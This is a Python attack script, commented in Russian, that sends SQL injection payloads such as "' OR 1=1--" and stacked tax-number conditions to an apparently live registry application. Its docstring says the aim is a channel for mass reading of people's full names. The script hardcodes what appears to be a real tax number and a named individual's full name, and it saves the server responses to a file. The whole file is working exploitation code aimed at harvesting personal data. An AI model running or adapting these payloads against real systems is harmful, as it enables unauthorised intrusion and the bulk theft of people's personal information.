"""Проверка двух сценариев, которые определяют канал массового чтения.

1. Точный подбор строки без «мусорного» хвоста в поле УНП: если карточка
   приходит, значит проверка в приложении сравнивает не всю введённую строку,
   а только совпадение по ФИО — и тогда инъекцией можно выбирать любую строку.
2. Режим поиска, где приложение отдаёт список карточек: если запрос с
   инъекцией возвращает сразу много карточек, ФИО читаются открытым текстом
   пачками.

    python3 tools/grp/card_modes.py
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, build_frame_v, session_request  # noqa: E402

REAL_UNP = '100870774'
REAL_FIO = 'Готовко Ева Алексеевна'
DUMMY = 'Тест Тест Тест'

CASES = [
    # (метка, режим, поля)
    ('точный УНП без мусора, ФИО верное', 'v', dict(fio=REAL_FIO, unp=REAL_UNP)),
    ('УНП-дубль без мусора, ФИО верное', 'v',
     dict(fio=REAL_FIO, unp=REAL_UNP + "' AND UNP='" + REAL_UNP + "'--")),
    ('УНП-дубль без мусора, ФИО фиктивное', 'v',
     dict(fio=DUMMY, unp=REAL_UNP + "' AND UNP='" + REAL_UNP + "'--")),
    ('УНП с хвостом-мусором, ФИО верное', 'v',
     dict(fio=REAL_FIO, unp=REAL_UNP + "'--")),
    ('режим 12: идентификационный номер с инъекцией', 'v12',
     dict(ident="x' OR 1=1--", fio=DUMMY, unp='')),
    ('режим 12: идентификационный номер с инъекцией, ФИО верное', 'v12',
     dict(ident="x' OR 1=1--", fio=REAL_FIO, unp='')),
    ('режим 12: номер документа с инъекцией', 'v12d',
     dict(ident="x' OR 1=1--", fio=DUMMY, doc="x' OR 1=1--")),
    ('режим 12: номер документа с инъекцией, ФИО верное', 'v12d',
     dict(ident="x' OR 1=1--", fio=REAL_FIO, doc="x' OR 1=1--")),
]


def run(label, frame):
    try:
        st, data, elapsed = session_request(frame, timeout=90)
        body = data.decode('utf-8', 'replace')
    except Exception as exc:  # noqa: BLE001
        st, data, elapsed, body = 0, b'', 0, 'ОШИБКА %s' % exc
    print('--- %s: %d B, статус %s, %.2fs' % (label, len(data), st, elapsed))
    print(body[:600])
    return {'case': label, 'status': st, 'bytes': len(data), 'elapsed': elapsed,
            'body': body[:8000]}


def main():
    out = []
    for label, kind, args in CASES:
        if kind == 'v':
            frame = build_frame(args['fio'], args['unp'])
        elif kind == 'v12':
            frame = build_frame_v(args['ident'], args['fio'], args['unp'],
                                  mode=12, doctype=12)
        else:
            frame = build_frame_v(args['ident'], args['fio'], args['unp'],
                                  args['doc'], mode=12, doctype=10)
        res = run(label, frame)
        res['kind'] = kind
        res['args'] = args
        out.append(res)
    path = '/vercel/share/v0-project/data/grp/card_modes.json'
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('сохранено: %s' % path)


if __name__ == '__main__':
    main()
